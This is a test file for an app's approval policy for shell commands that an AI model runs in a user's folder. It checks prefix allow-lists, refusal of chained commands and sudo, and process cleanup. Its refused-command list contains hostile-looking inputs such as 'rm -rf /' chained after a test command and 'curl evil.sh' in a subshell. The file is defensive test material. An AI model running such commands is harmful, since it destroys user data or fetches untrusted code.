import { test } from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import {
    alwaysAllowRefusal,
    isValidPrefix,
    matchesPrefix,
    matchingPrefix,
    suggestPrefix,
} from '../src/local/command-policy.ts';
import { childEnv, OutputCapture, runCommand, shellCommand } from '../src/local/command-runner.ts';
import { type ConfirmAnswer, type ConfirmRequest, executeCommand } from '../src/local/commands.ts';
import { GrantStore } from '../src/local/grants.ts';
import type { Grant } from '../src/local/paths.ts';
import { type CommandToolRequest, parseToolCancel, parseToolRequest } from '../src/local/protocol.ts';

const unix = process.platform !== 'win32';

test('refuses to always allow pipes, redirects, chains, subshells and sudo', () => {
    const refused = [
        'npm test | tee out.txt',
        'npm test > out.txt',
        'npm test 2>&1',
        'cat < secrets',
        'npm test && rm -rf /',
        'npm test || true',
        'npm test; rm -rf /',
        'npm test & curl evil.sh',
        'npm test $(curl evil.sh)',
        'npm test `curl evil.sh`',
        '(npm test)',
        'npm test\nrm -rf /',
        'npm test \\\nrm',
        'npm test $HOME',
        'sudo npm test',
        'npm test sudo',
        '/usr/bin/sudo ls',
        'doas make install',
        'npm test %PATH%',
        'npm test ^& del x',
        'echo !x!',
        '   ',
    ];
    for (const command of refused) {
        assert.notEqual(alwaysAllowRefusal(command), null, command);
        assert.equal(suggestPrefix(command), null, command);
        assert.equal(matchesPrefix(command, 'npm test'), false, command);
    }
    assert.match(alwaysAllowRefusal('a | b')!, /pipes/);
    assert.match(alwaysAllowRefusal('sudo ls')!, /administrator/);
});

test('suggests the leading plain words as the prefix', () => {
    const cases: [string, string | null][] = [
        ['npm test', 'npm test'],
        ['npm test -- --watch', 'npm test'],
        ['npm run test:unit', 'npm run test:unit'],
        ['git status', 'git status'],
        ['git status --short', 'git status'],
        ['cargo test -p omni-indexer', 'cargo test'],
        ['go test ./...', 'go test'],
        ['uv run pytest tests/unit -x', 'uv run pytest'],
        ['make', 'make'],
        ['pytest tests/test_app.py', 'pytest'],
        // Launchers would allow anything, and scripts in the folder can be edited by the assistant.
        ['python script.py', null],
        ['python -m pytest', null],
        ['node -e "process.exit(1)"', null],
        ['bash -c ls', null],
        ['npx jest', 'npx jest'],
        ['./run-tests.sh', null],
        ['FOO=1 npm test', null],
        ['"npm" test', null],
    ];
    for (const [command, prefix] of cases) assert.equal(suggestPrefix(command), prefix, command);
});

test('a prefix matches whole words only', () => {
    assert.ok(matchesPrefix('npm test', 'npm test'));
    assert.ok(matchesPrefix('  npm   test  --watch ', 'npm test'));
    assert.ok(!matchesPrefix('npm testx', 'npm test'));
    assert.ok(!matchesPrefix('npm', 'npm test'));
    assert.ok(!matchesPrefix('npx test', 'npm test'));
    assert.ok(!matchesPrefix('NPM test', 'npm test'));
    assert.equal(matchingPrefix('git status -s', ['npm test', 'git status']), 'git status');
    assert.equal(matchingPrefix('git push', ['npm test', 'git status']), null);
});

test('stored prefixes the app would never offer are ignored', () => {
    assert.ok(isValidPrefix('npm test'));
    for (const bad of ['', 'python', 'bash', 'npm test; rm', 'sudo', 'npm test --watch', './x', 'a b c d']) {
        assert.ok(!isValidPrefix(bad), bad);
        assert.ok(!matchesPrefix('python x', bad), bad);
    }
});

test('parses run_command requests and cancels', () => {
    const base = { id: 'q1', chat_id: 'c1', root_id: 'r1', tool: 'local_run_command', approval_id: 'a1' };
    const parsed = parseToolRequest({ ...base, input: { command: 'git status' } });
    assert.deepEqual(parsed.input, { command: 'git status', timeoutSeconds: 120 });
    assert.deepEqual(parseToolRequest({ ...base, input: { command: 'x', timeout_seconds: 600 } }).input, {
        command: 'x',
        timeoutSeconds: 600,
    });
    for (const input of [{}, { command: '  ' }, { command: 'x', timeout_seconds: 601 }, { command: 'x', timeout_seconds: 0 }, { command: 'x'.repeat(8001) }]) {
        assert.throws(() => parseToolRequest({ ...base, input }));
    }
    assert.equal(parseToolCancel({ id: 'q1' }), 'q1');
    assert.throws(() => parseToolCancel({}));
});

test('uses the login shell on macOS and Linux, cmd.exe on Windows', () => {
    assert.deepEqual(shellCommand('git status', 'linux', { SHELL: '/bin/zsh' }), {
        file: '/bin/zsh',
        args: ['-l', '-c', 'git status'],
        windowsVerbatimArguments: false,
    });
    assert.deepEqual(shellCommand('ls', 'darwin', { SHELL: '/usr/local/bin/nu' }).args, ['-c', 'ls']);
    assert.equal(shellCommand('ls', 'linux', {}).file, '/bin/sh');
    assert.equal(shellCommand('ls', 'linux', { SHELL: 'zsh' }).file, '/bin/sh');
    assert.deepEqual(shellCommand('npm test', 'win32', { ComSpec: 'C:\\Windows\\system32\\cmd.exe' }), {
        file: 'C:\\Windows\\system32\\cmd.exe',
        args: ['/d', '/s', '/c', '"npm test"'],
        windowsVerbatimArguments: true,
    });
});

test("strips the app's own variables from the child's environment", () => {
    const env = childEnv({
        PATH: '/usr/bin',
        HOME: '/home/me',
        ELECTRON_RUN_AS_NODE: '1',
        ELECTRON_NO_ATTACH_CONSOLE: '1',
        OMNI_WORKSPACE_URL: 'https://x',
        OMNI_UPDATE_FEED_URL: 'https://y',
        CHROME_DESKTOP: 'omni.desktop',
        GOOGLE_API_KEY: 'k',
        APPIMAGE: '/opt/Omni.AppImage',
        APPDIR: '/tmp/.mount',
        ORIGINAL_XDG_CURRENT_DESKTOP: 'GNOME',
        XDG_CURRENT_DESKTOP: 'Unity',
    });
    assert.deepEqual(env, {
        PATH: '/usr/bin',
        HOME: '/home/me',
        XDG_CURRENT_DESKTOP: 'GNOME',
        GIT_TERMINAL_PROMPT: '0',
    });
});

test('output keeps the head and the tail', () => {
    const capture = new OutputCapture(10, 10);
    capture.push(Buffer.from('0123456789abcdef'));
    capture.push(Buffer.from('ghijklmnopqrstuvwxyz'));
    assert.equal(capture.totalBytes, 36);
    assert.equal(capture.text(), '0123456789\n\n[… 16 bytes of output left out …]\n\nqrstuvwxyz');
    const small = new OutputCapture(10, 10);
    small.push(Buffer.from('short'));
    assert.equal(small.text(), 'short');
});

function tempDir(): { dir: string; cleanup: () => void } {
    const dir = realpathSync(mkdtempSync(path.join(tmpdir(), 'omni-cmd-')));
    return { dir, cleanup: () => rmSync(dir, { recursive: true, force: true }) };
}

const quickEnv = { ...process.env, SHELL: '/bin/sh' };

test('runs in the folder, reports the exit code and mixes stdout and stderr', { skip: !unix }, async () => {
    const { dir, cleanup } = tempDir();
    try {
        const run = await runCommand({
            command: 'pwd; echo out; echo err >&2; exit 3',
            cwd: dir,
            timeoutSeconds: 10,
            signal: new AbortController().signal,
            env: quickEnv,
        });
        assert.deepEqual(run.end, { kind: 'exited', code: 3 });
        assert.match(run.output, new RegExp(`^${dir}\\nout\\nerr\\n$`));
    } finally {
        cleanup();
    }
});

test('has no terminal and no input', { skip: !unix }, async () => {
    const { dir, cleanup } = tempDir();
    try {
        const run = await runCommand({
            command: 'if [ -t 0 ] || [ -t 1 ]; then echo tty; else echo no-tty; fi; read line; echo "read:$?"',
            cwd: dir,
            timeoutSeconds: 10,
            signal: new AbortController().signal,
            env: quickEnv,
        });
        assert.equal(run.output, 'no-tty\nread:1\n');
    } finally {
        cleanup();
    }
});

test('a timeout ends the whole process tree', { skip: !unix }, async () => {
    const { dir, cleanup } = tempDir();
    try {
        const pidFile = path.join(dir, 'pid');
        const run = await runCommand({
            command: `sleep 30 & echo $! > ${pidFile}; wait`,
            cwd: dir,
            timeoutSeconds: 1,
            signal: new AbortController().signal,
            env: quickEnv,
        });
        assert.equal(run.end.kind, 'timed-out');
        assert.ok(run.durationMs < 5000);
        await new Promise((r) => setTimeout(r, 300));
        assert.ok(!alive(Number(readFileSync(pidFile, 'utf8'))));
    } finally {
        cleanup();
    }
});

test('Stop ends the whole process tree', { skip: !unix }, async () => {
    const { dir, cleanup } = tempDir();
    try {
        const pidFile = path.join(dir, 'pid');
        const controller = new AbortController();
        const running = runCommand({
            command: `sh -c 'sleep 30' & echo $! > ${pidFile}; sleep 30`,
            cwd: dir,
            timeoutSeconds: 60,
            signal: controller.signal,
            env: quickEnv,
        });
        await new Promise((r) => setTimeout(r, 300));
        controller.abort();
        const run = await running;
        assert.equal(run.end.kind, 'stopped');
        await new Promise((r) => setTimeout(r, 300));
        assert.ok(!alive(Number(readFileSync(pidFile, 'utf8'))));
    } finally {
        cleanup();
    }
});

test('background processes die when the command exits', { skip: !unix }, async () => {
    const { dir, cleanup } = tempDir();
    try {
        const pidFile = path.join(dir, 'pid');
        const run = await runCommand({
            command: `sleep 30 & echo $! > ${pidFile}; echo started`,
            cwd: dir,
            timeoutSeconds: 10,
            signal: new AbortController().signal,
            env: quickEnv,
        });
        assert.deepEqual(run.end, { kind: 'exited', code: 0 });
        assert.ok(run.durationMs < 3000);
        await new Promise((r) => setTimeout(r, 300));
        assert.ok(!alive(Number(readFileSync(pidFile, 'utf8'))));
    } finally {
        cleanup();
    }
});

test('long output is cut to the head and the tail', { skip: !unix }, async () => {
    const { dir, cleanup } = tempDir();
    try {
        const run = await runCommand({
            command: 'seq 1 200000',
            cwd: dir,
            timeoutSeconds: 20,
            signal: new AbortController().signal,
            env: quickEnv,
        });
        assert.ok(run.outputBytes > 1_000_000);
        assert.ok(Buffer.byteLength(run.output) < 200 * 1024);
        assert.ok(run.output.startsWith('1\n2\n3\n'));
        assert.ok(run.output.endsWith('199999\n200000\n'));
        assert.match(run.output, /KB of output left out/);
    } finally {
        cleanup();
    }
});

function alive(pid: number): boolean {
    try {
        process.kill(pid, 0);
        return true;
    } catch {
        return false;
    }
}

interface Harness {
    dir: string;
    grant: Grant;
    asked: ConfirmRequest[];
    allowed: string[];
    run: (command: string, answer?: ConfirmAnswer, signal?: AbortSignal) => ReturnType<typeof executeCommand>;
    cleanup: () => void;
}

function harness(change: Partial<Grant> = {}): Harness {
    const { dir, cleanup } = tempDir();
    writeFileSync(path.join(dir, 'file.txt'), 'hello\n');
    const grant: Grant = {
        rootId: 'r1',
        path: dir,
        label: 'project',
        readOnly: false,
        allowEnvFiles: false,
        allowCommands: true,
        commandPrefixes: [],
        ...change,
    };
    const asked: ConfirmRequest[] = [];
    const allowed: string[] = [];
    let n = 0;
    return {
        dir,
        grant,
        asked,
        allowed,
        run: (command, answer = { run: true, alwaysAllow: false }, signal = new AbortController().signal) => {
            const request: CommandToolRequest = {
                id: `q${++n}`,
                chatId: 'c1',
                rootId: 'r1',
                approvalId: 'a1',
                tool: 'local_run_command',
                input: { command, timeoutSeconds: 10 },
            };
            return executeCommand(
                request,
                {
                    getGrant: (id) => (id === grant.rootId ? grant : null),
                    confirm: async (ask) => {
                        asked.push(ask);
                        return answer;
                    },
                    allowPrefix: (_rootId, prefix) => {
                        allowed.push(prefix);
                        grant.commandPrefixes.push(prefix);
                    },
                },
                signal,
            );
        },
        cleanup,
    };
}

test('asks on the device, then runs and reports the exit code', { skip: !unix }, async () => {
    const h = harness();
    try {
        const { result, outcome, exitCode } = await h.run('cat file.txt; exit 1');
        assert.equal(outcome, 'confirmed');
        assert.equal(exitCode, 1);
        assert.equal(result.ok, true);
        assert.equal(result.command!.decision, 'approved');
        assert.equal(result.command!.exit_code, 1);
        assert.ok(!Number.isNaN(Date.parse(result.command!.decided_at)));
        assert.match(result.content!, /^hello\n\n\[Exit code 1, after /);
        assert.deepEqual(
            h.asked.map(({ command, folderLabel, offeredPrefix, noPrefixReason }) => ({
                command,
                folderLabel,
                offeredPrefix,
                noPrefixReason,
            })),
            [{ command: 'cat file.txt; exit 1', folderLabel: 'project', offeredPrefix: null, noPrefixReason: 'it uses pipes, redirects, several commands or shell expansions' }],
        );
    } finally {
        h.cleanup();
    }
});

test('"Always allow" stores the prefix, and later matching commands run without asking', { skip: !unix }, async () => {
    const h = harness();
    try {
        const first = await h.run('echo hi --first', { run: true, alwaysAllow: true });
        assert.equal(first.outcome, 'confirmed');
        assert.deepEqual(h.allowed, ['echo hi']);
        const second = await h.run('echo hi again');
        assert.equal(second.outcome, 'allowed-by-prefix');
        assert.deepEqual({ ...second.result.command, decided_at: null }, {
            decision: 'allowed_by_prefix',
            prefix: 'echo hi',
            decided_at: null,
            exit_code: 0,
        });
        assert.match(second.result.content!, /^hi again\n/);
        assert.equal(h.asked.length, 1);
        // A chained command never rides on an allowed prefix.
        await h.run('echo hi; echo bye');
        assert.equal(h.asked.length, 2);
    } finally {
        h.cleanup();
    }
});

test('a declined command does not run', { skip: !unix }, async () => {
    const h = harness();
    try {
        const { result, outcome } = await h.run('touch made.txt', { run: false });
        assert.equal(outcome, 'declined');
        assert.equal(result.ok, false);
        assert.match(result.error!, /chose not to run/);
        assert.equal(result.command!.decision, 'declined');
        assert.equal(result.command!.exit_code, null);
        assert.throws(() => readFileSync(path.join(h.dir, 'made.txt')));
    } finally {
        h.cleanup();
    }
});

test('refuses when commands are off or the folder is read-only, without asking', async () => {
    for (const change of [{ allowCommands: false }, { readOnly: true }]) {
        const h = harness(change);
        try {
            const { result, outcome } = await h.run('git status');
            assert.equal(outcome, 'refused');
            assert.equal(result.ok, false);
            assert.equal(result.command, null);
            assert.equal(h.asked.length, 0);
        } finally {
            h.cleanup();
        }
    }
});

test('a cancel while the question is up means the command never runs', { skip: !unix }, async () => {
    const h = harness();
    try {
        const controller = new AbortController();
        controller.abort();
        const { result } = await h.run('touch made.txt', { run: true, alwaysAllow: false }, controller.signal);
        assert.equal(result.ok, false);
        assert.throws(() => readFileSync(path.join(h.dir, 'made.txt')));
    } finally {
        h.cleanup();
    }
});

test('runs git status in a repository', { skip: !unix }, async () => {
    const h = harness();
    try {
        execFileSync('git', ['init', '-q'], { cwd: h.dir });
        const { result } = await h.run('git status --short');
        assert.match(result.content!, /\?\? file\.txt/);
        assert.match(result.content!, /\[Exit code 0, after /);
    } finally {
        h.cleanup();
    }
});

test('grant files from before commands load with commands off, and bad prefixes are dropped', () => {
    const { dir, cleanup } = tempDir();
    try {
        const file = path.join(dir, 'folders.json');
        writeFileSync(
            file,
            JSON.stringify({
                noticeShown: true,
                folders: [
                    { rootId: 'a', path: '/x/a', label: 'a', readOnly: false, allowEnvFiles: false },
                    {
                        rootId: 'b',
                        path: '/x/b',
                        label: 'b',
                        readOnly: false,
                        allowEnvFiles: false,
                        allowCommands: true,
                        commandPrefixes: ['npm test', 'python', 'rm -rf; x'],
                    },
                    { rootId: 'c', path: '/x/c', label: 'c', readOnly: true, allowEnvFiles: false, allowCommands: true, commandPrefixes: [] },
                ],
            }),
        );
        const store = new GrantStore(file);
        assert.deepEqual(
            store.announcement(),
            [
                { root_id: 'a', label: 'a', read_only: false, allow_commands: false },
                { root_id: 'b', label: 'b', read_only: false, allow_commands: true },
                { root_id: 'c', label: 'c', read_only: true, allow_commands: false },
            ],
        );
        store.addCommandPrefix('b', 'git status');
        assert.throws(() => store.addCommandPrefix('b', 'bash'));
        store.update('b', { readOnly: true });
        assert.equal(store.get('b')!.allowCommands, false);
        assert.deepEqual(store.get('b')!.commandPrefixes, ['npm test', 'git status']);
        store.removeCommandPrefix('b', 'npm test');
        assert.deepEqual(store.get('b')!.commandPrefixes, ['git status']);
    } finally {
        cleanup();
    }
});
